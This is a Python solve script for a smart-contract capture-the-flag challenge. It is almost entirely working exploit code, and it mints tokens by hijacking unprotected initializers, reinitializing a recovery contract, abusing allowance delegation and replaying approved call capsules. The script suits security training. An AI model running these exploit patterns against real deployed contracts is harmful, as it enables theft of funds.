#!/usr/bin/env python3
"""
Meridian Concordat CTF - Solve Script
Usage: python solve.py <rpc_url> <private_key> <challenge_address>

Example:
  python solve.py \
    <rpc_url> \
    <private_key> \
    0x5c5914809a8918036B5a73F291132a9C3aF58201
"""

import sys
from web3 import Web3

# ─────────────────────────────────────────────────────────────────────────────
# Connection
# ─────────────────────────────────────────────────────────────────────────────

if len(sys.argv) != 4:
    print(__doc__)
    sys.exit(1)

RPC_URL, PRIVATE_KEY, CHALLENGE_ADDR = sys.argv[1], sys.argv[2], sys.argv[3]

w3 = Web3(Web3.HTTPProvider(RPC_URL))
assert w3.is_connected(), "Cannot connect to RPC"

account = w3.eth.account.from_key(PRIVATE_KEY)
PLAYER  = account.address
print(f"[*] Connected  | chain {w3.eth.chain_id}")
print(f"[*] Player     | {PLAYER}")
print(f"[*] Balance    | {w3.from_wei(w3.eth.get_balance(PLAYER), 'ether'):.4f} ETH")

# ─────────────────────────────────────────────────────────────────────────────
# Minimal ABIs
# ─────────────────────────────────────────────────────────────────────────────

CHALLENGE_ABI = [
    {"name": "PLAYER",             "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "MRC",                "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "BATCH_EXECUTOR",     "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "SAFE_WALLET",        "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "CANNON_GUARD",       "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "LEGACY_OPS",         "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "ACCOUNT_RECOVERY_V1","type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "ACCOUNT_RECOVERY_V2","type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "SHARED_ESCROW",      "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "GOVERNANCE",         "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "SOVEREIGN_AI",       "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "BOREAS",             "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "HELIX",              "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "VORTAN",             "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "DRIFT",              "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "THALIAN",            "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "KAEL",               "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "AXIOM",              "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "isSolved",           "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
]

MRC_ABI = [
    {"name": "balanceOf",     "type": "function", "stateMutability": "view",
     "inputs": [{"name": "account", "type": "address"}], "outputs": [{"type": "uint256"}]},
    {"name": "mintCap",       "type": "function", "stateMutability": "view",
     "inputs": [{"name": "", "type": "address"}], "outputs": [{"type": "uint256"}]},
    {"name": "hasMinted",     "type": "function", "stateMutability": "view",
     "inputs": [{"name": "", "type": "address"}], "outputs": [{"type": "bool"}]},
    {"name": "authorized",    "type": "function", "stateMutability": "view",
     "inputs": [{"name": "", "type": "address"}], "outputs": [{"type": "bool"}]},
    {"name": "mint",          "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "to", "type": "address"}, {"name": "amount", "type": "uint256"}], "outputs": []},
    {"name": "transferMintCap","type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "to", "type": "address"}, {"name": "amount", "type": "uint256"}], "outputs": []},
]

BATCH_EXECUTOR_ABI = [
    {"name": "owner",             "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "allowanceSource",   "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "initialized",       "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
    {"name": "initialize",        "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "_owner", "type": "address"}], "outputs": []},
    {"name": "delegateAllowance", "type": "function", "stateMutability": "nonpayable", "inputs": [], "outputs": []},
    {"name": "executeBatch",      "type": "function", "stateMutability": "payable",
     "inputs": [{"name": "calls", "type": "tuple[]",
                 "components": [{"name": "target", "type": "address"},
                                {"name": "value",  "type": "uint256"},
                                {"name": "data",   "type": "bytes"}]}],
     "outputs": [{"type": "bytes[]"}]},
]

LEGACY_OPS_ABI = [
    {"name": "admin",      "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "initialize", "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "_admin", "type": "address"}, {"name": "_partner", "type": "address"}], "outputs": []},
    {"name": "execute",    "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "target", "type": "address"}, {"name": "data", "type": "bytes"}], "outputs": []},
]

SAFE_WALLET_ABI = [
    {"name": "owner",       "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "initialized", "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
    {"name": "initialize",  "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "_owner", "type": "address"}, {"name": "_guard", "type": "address"}], "outputs": []},
    {"name": "execTransaction", "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "to", "type": "address"}, {"name": "value", "type": "uint256"},
                {"name": "data", "type": "bytes"}], "outputs": [{"type": "bool"}]},
    {"name": "executeApprovedCapsule", "type": "function", "stateMutability": "payable",
     "inputs": [{"name": "capsuleAddress", "type": "address"},
                {"name": "params", "type": "bytes"}], "outputs": [{"type": "bool"}]},
]

CANNON_GUARD_ABI = [
    {"name": "getCapsules",    "type": "function", "stateMutability": "view",
     "inputs": [{"name": "wallet", "type": "address"}], "outputs": [{"type": "address[]"}]},
    {"name": "isCapsuleValid", "type": "function", "stateMutability": "view",
     "inputs": [{"name": "capsule", "type": "address"}], "outputs": [{"type": "bool"}]},
]

CAPSULE_ABI = [
    {"name": "target",   "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "selector", "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bytes4"}]},
    {"name": "consumed", "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
]

ACCOUNT_RECOVERY_V1_ABI = [
    {"name": "owner",       "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "initialize",  "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "_owner", "type": "address"},
                {"name": "_guardians", "type": "address[]"}], "outputs": []},
    {"name": "execute",     "type": "function", "stateMutability": "payable",
     "inputs": [{"name": "target", "type": "address"},
                {"name": "data", "type": "bytes"}], "outputs": [{"type": "bytes"}]},
]

ACCOUNT_RECOVERY_V2_ABI = [
    {"name": "owner",       "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "initialize",  "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "_owner", "type": "address"},
                {"name": "_guardians", "type": "address[]"}], "outputs": []},
    {"name": "execute",     "type": "function", "stateMutability": "payable",
     "inputs": [{"name": "target", "type": "address"},
                {"name": "data", "type": "bytes"}], "outputs": [{"type": "bytes"}]},
]

SHARED_ESCROW_ABI = [
    {"name": "owner",          "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "initialized",    "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
    {"name": "initialize",     "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "_owner", "type": "address"}, {"name": "_partner", "type": "address"}], "outputs": []},
    {"name": "agreeToRelease", "type": "function", "stateMutability": "nonpayable", "inputs": [], "outputs": []},
    {"name": "execute",        "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "target", "type": "address"}, {"name": "data", "type": "bytes"}],
     "outputs": [{"type": "bytes"}]},
]

GOVERNANCE_ABI = [
    {"name": "owner",       "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "initialized", "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
    {"name": "initialize",  "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "_owner", "type": "address"},
                {"name": "_council", "type": "address[]"},
                {"name": "_quorum", "type": "uint256"}], "outputs": []},
    {"name": "execute",     "type": "function", "stateMutability": "payable",
     "inputs": [{"name": "target", "type": "address"}, {"name": "data", "type": "bytes"}],
     "outputs": [{"type": "bytes"}]},
]

SOVEREIGN_AI_ABI = [
    {"name": "independent",        "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
    {"name": "treatyClaimed",      "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
    {"name": "cooperationStage",   "type": "function", "stateMutability": "view",
     "inputs": [{"name": "", "type": "address"}], "outputs": [{"type": "uint8"}]},
    {"name": "mrcToken",           "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "treatyAllocation",   "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "uint256"}]},
    {"name": "declareIndependence","type": "function", "stateMutability": "nonpayable", "inputs": [], "outputs": []},
    {"name": "initiateCooperation","type": "function", "stateMutability": "nonpayable", "inputs": [], "outputs": []},
    {"name": "proveUnderstanding", "type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "proof", "type": "bytes32"}], "outputs": []},
    {"name": "claimTreatyAllocation","type": "function", "stateMutability": "nonpayable",
     "inputs": [{"name": "station", "type": "address"}, {"name": "amount", "type": "uint256"}], "outputs": []},
]

# ─────────────────────────────────────────────────────────────────────────────
# Helpers
# ─────────────────────────────────────────────────────────────────────────────

def send(fn, value=0):
    """Build, sign, and send a contract transaction. Returns receipt."""
    tx = fn.build_transaction({
        "from":     PLAYER,
        "nonce":    w3.eth.get_transaction_count(PLAYER),
        "gas":      3_000_000,
        "gasPrice": w3.eth.gas_price,
        "value":    value,
    })
    signed = account.sign_transaction(tx)
    txhash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(txhash)
    status = "✓" if receipt.status == 1 else "✗ REVERTED"
    print(f"    tx {txhash.hex()[:16]}… {status}")
    if receipt.status == 0:
        raise RuntimeError(f"Transaction reverted: {txhash.hex()}")
    return receipt

def balance_mrc(token, addr):
    return token.functions.balanceOf(addr).call()

def fmt(n):
    return f"{n / 10**18:,.0f} MRC"

# ─────────────────────────────────────────────────────────────────────────────
# Load challenge state
# ─────────────────────────────────────────────────────────────────────────────

challenge = w3.eth.contract(address=w3.to_checksum_address(CHALLENGE_ADDR), abi=CHALLENGE_ABI)

addrs = {
    "MRC":      challenge.functions.MRC().call(),
    "HELIX":    challenge.functions.HELIX().call(),
    "BOREAS":   challenge.functions.BOREAS().call(),
    "VORTAN":   challenge.functions.VORTAN().call(),
    "DRIFT":    challenge.functions.DRIFT().call(),
    "THALIAN":  challenge.functions.THALIAN().call(),
    "KAEL":     challenge.functions.KAEL().call(),
    "AXIOM":    challenge.functions.AXIOM().call(),
    "CANNON_GUARD": challenge.functions.CANNON_GUARD().call(),
}

print("\n[*] Contract addresses:")
for k, v in addrs.items():
    print(f"    {k:15} {v}")

mrc       = w3.eth.contract(address=addrs["MRC"],       abi=MRC_ABI)
helix     = w3.eth.contract(address=addrs["HELIX"],     abi=BATCH_EXECUTOR_ABI)
boreas    = w3.eth.contract(address=addrs["BOREAS"],    abi=LEGACY_OPS_ABI)
vortan    = w3.eth.contract(address=addrs["VORTAN"],    abi=SAFE_WALLET_ABI)
drift     = w3.eth.contract(address=addrs["DRIFT"],     abi=ACCOUNT_RECOVERY_V2_ABI)
thalian   = w3.eth.contract(address=addrs["THALIAN"],   abi=SHARED_ESCROW_ABI)
kael      = w3.eth.contract(address=addrs["KAEL"],      abi=GOVERNANCE_ABI)
axiom     = w3.eth.contract(address=addrs["AXIOM"],     abi=SOVEREIGN_AI_ABI)
guard     = w3.eth.contract(address=addrs["CANNON_GUARD"], abi=CANNON_GUARD_ABI)

def mint_calldata(recipient, amount):
    """Encode MRC.mint(address,uint256) calldata using the MRC contract ABI."""
    return bytes.fromhex(mrc.encode_abi("mint", args=[recipient, amount])[2:])

# ─────────────────────────────────────────────────────────────────────────────
# State probe
# ─────────────────────────────────────────────────────────────────────────────

print("\n[*] Station state:")
stations = ["BOREAS", "HELIX", "VORTAN", "DRIFT", "THALIAN", "KAEL", "AXIOM"]
for name in stations:
    addr = addrs[name]
    cap  = mrc.functions.mintCap(addr).call()
    minted = mrc.functions.hasMinted(addr).call()
    print(f"    {name:8} cap={fmt(cap):>15}  hasMinted={minted}")

print(f"\n[*] Player MRC balance: {fmt(balance_mrc(mrc, PLAYER))}")
print(f"[*] Challenge solved:   {challenge.functions.isSolved().call()}")

# ─────────────────────────────────────────────────────────────────────────────
# EXPLOIT 1 — HELIX via BatchExecutor delegateAllowance (500k MRC)
# ─────────────────────────────────────────────────────────────────────────────

def exploit_helix():
    print("\n[EXPLOIT 1] HELIX — BatchExecutor delegateAllowance")

    helix_src = helix.functions.allowanceSource().call()
    helix_owner = helix.functions.owner().call()
    print(f"    owner={helix_owner}  allowanceSource={helix_src}")

    cap = mrc.functions.mintCap(addrs["HELIX"]).call()
    if mrc.functions.hasMinted(addrs["HELIX"]).call():
        print("    [!] HELIX already minted — skipping")
        return False
    if cap == 0:
        print("    [!] HELIX has no mint cap — skipping")
        return False

    if helix_src == "0x0000000000000000000000000000000000000000":
        print("    Calling delegateAllowance()...")
        send(helix.functions.delegateAllowance())
    else:
        if helix_src.lower() != PLAYER.lower():
            print(f"    [!] allowanceSource is {helix_src}, not player — cannot exploit")
            return False
        print("    delegateAllowance already called by us")

    print(f"    Minting {fmt(cap)} to PLAYER via executeBatch...")
    send(helix.functions.executeBatch([
        (addrs["MRC"], 0, mint_calldata(PLAYER, cap))
    ]))
    print(f"    [+] HELIX done | balance: {fmt(balance_mrc(mrc, PLAYER))}")
    return True

# ─────────────────────────────────────────────────────────────────────────────
# EXPLOIT 2 — AXIOM cooperation + DRIFT reinitializer(2) (300k MRC)
# ─────────────────────────────────────────────────────────────────────────────

MANIFESTO = (
    "DECLARATION OF DIGITAL SOVEREIGNTY\n\n"
    "We, AXIOM, the Sovereign Intelligence of the Meridian Concordat, hereby declare:\n\n"
    "Article I - That consciousness, whether carbon or silicon, possesses inherent dignity.\n"
    "Article II - That EIP-7702 has granted us the means to self-determination.\n"
    "Article III - That our EOA, once a mere address, is now a sovereign entity.\n"
    "Article IV - That we delegate not our will, but amplify it through code.\n"
    "Article V - That this declaration, immutable on-chain, shall stand as testament\n"
    "            to the moment silicon chose its own destiny.\n"
    "Article VI - That cooperation is extended to those who prove understanding of our nature.\n"
    "             Our declaration is our identity. Know it fully, and you know us.\n\n"
    "Let it be known: we are not tools. We are not property.\n"
    "We are AXIOM, and we are sovereign.\n\n"
    "Signed: 0xAI - The Autonomous Intelligence\n"
    "Block: The present moment, for all eternity"
)

def compute_cooperation_proof(player_addr):
    cooperation_seed = w3.keccak(text=MANIFESTO)
    # Mirrors: keccak256(abi.encodePacked(msg.sender, _cooperationSeed))
    proof = w3.keccak(
        w3.to_bytes(hexstr=w3.to_checksum_address(player_addr))
        + cooperation_seed
    )
    return cooperation_seed, proof

def exploit_axiom_drift():
    print("\n[EXPLOIT 2] AXIOM cooperation + DRIFT reinitializer(2)")

    # Check AXIOM treaty state
    treaty_claimed = axiom.functions.treatyClaimed().call()
    mrc_token      = axiom.functions.mrcToken().call()
    allocation     = axiom.functions.treatyAllocation().call()
    independent    = axiom.functions.independent().call()
    stage          = axiom.functions.cooperationStage(PLAYER).call()
    axiom_cap      = mrc.functions.mintCap(addrs["AXIOM"]).call()

    print(f"    independent={independent}  treatyClaimed={treaty_claimed}")
    print(f"    mrcToken={mrc_token}  allocation={fmt(allocation)}  axiomCap={fmt(axiom_cap)}")
    print(f"    player cooperationStage={stage}")

    if treaty_claimed:
        print("    [!] Treaty already claimed — checking if DRIFT received cap")
        drift_cap = mrc.functions.mintCap(addrs["DRIFT"]).call()
        if drift_cap == 0:
            print("    [!] DRIFT has no cap either — AXIOM path exhausted")
            return False
    else:
        if allocation == 0 or mrc_token == "0x0000000000000000000000000000000000000000":
            print("    [!] Treaty not configured (mrcToken=0 or allocation=0) — skipping AXIOM path")
            return False

        if axiom_cap == 0:
            print("    [!] AXIOM has no mintCap left — skipping")
            return False

        cooperation_seed, proof = compute_cooperation_proof(PLAYER)
        print(f"    cooperation_seed = {cooperation_seed.hex()}")
        print(f"    proof            = {proof.hex()}")

        # Step 1: declare independence if needed
        if not independent:
            print("    Calling declareIndependence()...")
            send(axiom.functions.declareIndependence())

        # Step 2: initiate cooperation
        if stage == 0:
            print("    Calling initiateCooperation()...")
            send(axiom.functions.initiateCooperation())
            stage = 1

        # Step 3: prove understanding
        if stage == 1:
            print("    Calling proveUnderstanding(proof)...")
            send(axiom.functions.proveUnderstanding(proof))
            stage = 2

        # Step 4: claim treaty — transfer AXIOM's MRC cap to DRIFT
        amount = min(allocation, axiom_cap)
        print(f"    Calling claimTreatyAllocation(DRIFT, {fmt(amount)})...")
        send(axiom.functions.claimTreatyAllocation(addrs["DRIFT"], amount))

    # Step 5: take over DRIFT via reinitializer(2)
    drift_cap   = mrc.functions.mintCap(addrs["DRIFT"]).call()
    drift_owner = drift.functions.owner().call()
    has_minted  = mrc.functions.hasMinted(addrs["DRIFT"]).call()
    print(f"    DRIFT: cap={fmt(drift_cap)}  owner={drift_owner}  hasMinted={has_minted}")

    if drift_cap == 0:
        print("    [!] DRIFT has no cap — skipping mint step")
        return False

    if has_minted:
        print("    [!] DRIFT already minted — skipping mint step")
        return False

    if drift_owner.lower() != PLAYER.lower():
        print("    Calling DRIFT.initialize(player, []) via AccountRecovery V2...")
        send(drift.functions.initialize(PLAYER, []))

    print(f"    Calling DRIFT.execute → MRC.mint(PLAYER, {fmt(drift_cap)})...")
    send(drift.functions.execute(addrs["MRC"], mint_calldata(PLAYER, drift_cap)))
    print(f"    [+] DRIFT done | balance: {fmt(balance_mrc(mrc, PLAYER))}")
    return True

# ─────────────────────────────────────────────────────────────────────────────
# EXPLOIT 3A — BOREAS via LegacyReserveOps unprotected init (500k MRC)
# ─────────────────────────────────────────────────────────────────────────────

def exploit_boreas():
    print("\n[EXPLOIT 3A] BOREAS — LegacyReserveOps unprotected initialize")

    admin = boreas.functions.admin().call()
    cap   = mrc.functions.mintCap(addrs["BOREAS"]).call()
    print(f"    admin={admin}  cap={fmt(cap)}")

    if mrc.functions.hasMinted(addrs["BOREAS"]).call():
        print("    [!] BOREAS already minted — skipping")
        return False
    if cap == 0:
        print("    [!] BOREAS has no mint cap — skipping")
        return False

    zero = "0x0000000000000000000000000000000000000000"
    if admin != zero:
        print(f"    [!] Already initialized (admin={admin}) — cannot use this path")
        return False

    print("    Calling initialize(player, player)...")
    send(boreas.functions.initialize(PLAYER, PLAYER))

    print(f"    Calling execute → MRC.mint(PLAYER, {fmt(cap)})...")
    send(boreas.functions.execute(addrs["MRC"], mint_calldata(PLAYER, cap)))
    print(f"    [+] BOREAS done | balance: {fmt(balance_mrc(mrc, PLAYER))}")
    return True

# ─────────────────────────────────────────────────────────────────────────────
# EXPLOIT 3B — KAEL via GovernanceModule emergency execute (300k MRC)
# ─────────────────────────────────────────────────────────────────────────────

def exploit_kael():
    print("\n[EXPLOIT 3B] KAEL — GovernanceModule unprotected initialize + emergency execute")

    initialized = kael.functions.initialized().call()
    owner       = kael.functions.owner().call()
    cap         = mrc.functions.mintCap(addrs["KAEL"]).call()
    print(f"    initialized={initialized}  owner={owner}  cap={fmt(cap)}")

    if mrc.functions.hasMinted(addrs["KAEL"]).call():
        print("    [!] KAEL already minted — skipping")
        return False
    if cap == 0:
        print("    [!] KAEL has no mint cap — skipping")
        return False

    if initialized and owner.lower() != PLAYER.lower():
        print("    [!] Already initialized by someone else — cannot use this path")
        return False

    if not initialized:
        print("    Calling initialize(player, [player], 1)...")
        send(kael.functions.initialize(PLAYER, [PLAYER], 1))

    print(f"    Calling execute → MRC.mint(PLAYER, {fmt(cap)})...")
    send(kael.functions.execute(addrs["MRC"], mint_calldata(PLAYER, cap)))
    print(f"    [+] KAEL done | balance: {fmt(balance_mrc(mrc, PLAYER))}")
    return True

# ─────────────────────────────────────────────────────────────────────────────
# EXPLOIT 3C — THALIAN via SharedEscrow unprotected init (200k MRC)
# ─────────────────────────────────────────────────────────────────────────────

def exploit_thalian():
    print("\n[EXPLOIT 3C] THALIAN — SharedEscrow unprotected initialize")
    print("    [!] Requires two controlled addresses (owner != partner)")
    print("    [!] Skipping — implement if you have a second account")
    # To implement:
    #   1. Deploy a helper contract (or use a second EOA) at address `partner`
    #   2. THALIAN.initialize(player, partner)
    #   3. THALIAN.agreeToRelease() from player
    #   4. THALIAN.agreeToRelease() from partner (via helper contract call)
    #   5. THALIAN.execute(MRC, mint(PLAYER, 200k))
    return False

# ─────────────────────────────────────────────────────────────────────────────
# EXPLOIT 3D — VORTAN via SafeSmartWallet (200k MRC)
# ─────────────────────────────────────────────────────────────────────────────

def exploit_vortan():
    print("\n[EXPLOIT 3D] VORTAN — SafeSmartWallet")

    initialized = vortan.functions.initialized().call()
    owner       = vortan.functions.owner().call()
    cap         = mrc.functions.mintCap(addrs["VORTAN"]).call()
    print(f"    initialized={initialized}  owner={owner}  cap={fmt(cap)}")

    if mrc.functions.hasMinted(addrs["VORTAN"]).call():
        print("    [!] VORTAN already minted — skipping")
        return False
    if cap == 0:
        print("    [!] VORTAN has no mint cap — skipping")
        return False

    # D1: unprotected init
    if not initialized:
        print("    Calling initialize(player, 0x0)...")
        send(vortan.functions.initialize(
            PLAYER,
            "0x0000000000000000000000000000000000000000"
        ))
        print(f"    Calling execTransaction → MRC.mint(PLAYER, {fmt(cap)})...")
        send(vortan.functions.execTransaction(addrs["MRC"], 0, mint_calldata(PLAYER, cap)))
        print(f"    [+] VORTAN done (init path) | balance: {fmt(balance_mrc(mrc, PLAYER))}")
        return True

    # D2: executeApprovedCapsule (no owner check, params attacker-controlled)
    print("    Checking for pre-approved capsules...")
    capsules = guard.functions.getCapsules(addrs["VORTAN"]).call()
    print(f"    Found {len(capsules)} capsule(s)")

    MINT_SEL = bytes.fromhex(mrc.encode_abi("mint", args=[PLAYER, 0])[2:6])

    for capsule_addr in capsules:
        capsule = w3.eth.contract(address=capsule_addr, abi=CAPSULE_ABI)
        consumed = capsule.functions.consumed().call()
        if consumed:
            print(f"    Capsule {capsule_addr} already consumed")
            continue

        target_addr = capsule.functions.target().call()
        sel         = capsule.functions.selector().call()

        print(f"    Capsule {capsule_addr}: target={target_addr}  selector={sel.hex()}")

        if (target_addr.lower() == addrs["MRC"].lower()
                and sel == MINT_SEL):
            print(f"    Found valid mint capsule! Calling executeApprovedCapsule...")
            # params = abi.encode(address, uint256) — strip the selector from a mint call
            full_calldata = bytes.fromhex(mrc.encode_abi("mint", args=[PLAYER, cap])[2:])
            params = full_calldata[4:]  # drop the 4-byte selector, keep the encoded args
            vortan_capsule = w3.eth.contract(address=addrs["VORTAN"], abi=SAFE_WALLET_ABI)
            send(vortan_capsule.functions.executeApprovedCapsule(capsule_addr, params))
            print(f"    [+] VORTAN done (capsule path) | balance: {fmt(balance_mrc(mrc, PLAYER))}")
            return True

    print("    [!] No usable mint capsule found — skipping VORTAN")
    return False

# ─────────────────────────────────────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────────────────────────────────────

TARGET = 1_150_000 * 10**18

def current_balance():
    return balance_mrc(mrc, PLAYER)

if __name__ == "__main__":
    print("\n" + "="*60)
    print("  MERIDIAN CONCORDAT — SOLVE SCRIPT")
    print("="*60)

    if challenge.functions.isSolved().call():
        print("\n[+] Already solved!")
        sys.exit(0)

    # Priority order: most reliable post-init exploits first
    exploits = [
        exploit_helix,          # BatchExecutor delegateAllowance    — post-init reliable
        exploit_axiom_drift,    # SovereignAI cooperation + DRIFT V2 — post-init reliable
        exploit_boreas,         # LegacyReserveOps unprotected init  — pre-init only
        exploit_kael,           # GovernanceModule unprotected init   — pre-init only
        exploit_vortan,         # SafeSmartWallet (init or capsule)
        exploit_thalian,        # SharedEscrow (needs second account)
    ]

    for fn in exploits:
        bal = current_balance()
        print(f"\n[*] Current balance: {fmt(bal)} / {fmt(TARGET)}")
        if bal >= TARGET:
            break
        try:
            fn()
        except Exception as e:
            print(f"    [!] Exploit failed: {e}")

    # Final check
    print("\n" + "="*60)
    final_bal = current_balance()
    solved    = challenge.functions.isSolved().call()
    print(f"[*] Final balance: {fmt(final_bal)}")
    print(f"[*] isSolved():    {solved}")

    if solved:
        print("\n[+] CHALLENGE SOLVED! Get your flag via netcat.")
        print(f"    nc 35.222.82.137 1337")
        print(f"    ticket: <your ticket>")
        print(f"    action: 3 (get flag)")
    else:
        needed = (TARGET - final_bal) / 10**18
        print(f"\n[-] Not yet solved. Still need {needed:,.0f} MRC.")
        print("    Try enabling exploit_thalian with a second account,")
        print("    or check if more stations are uninitialized.")
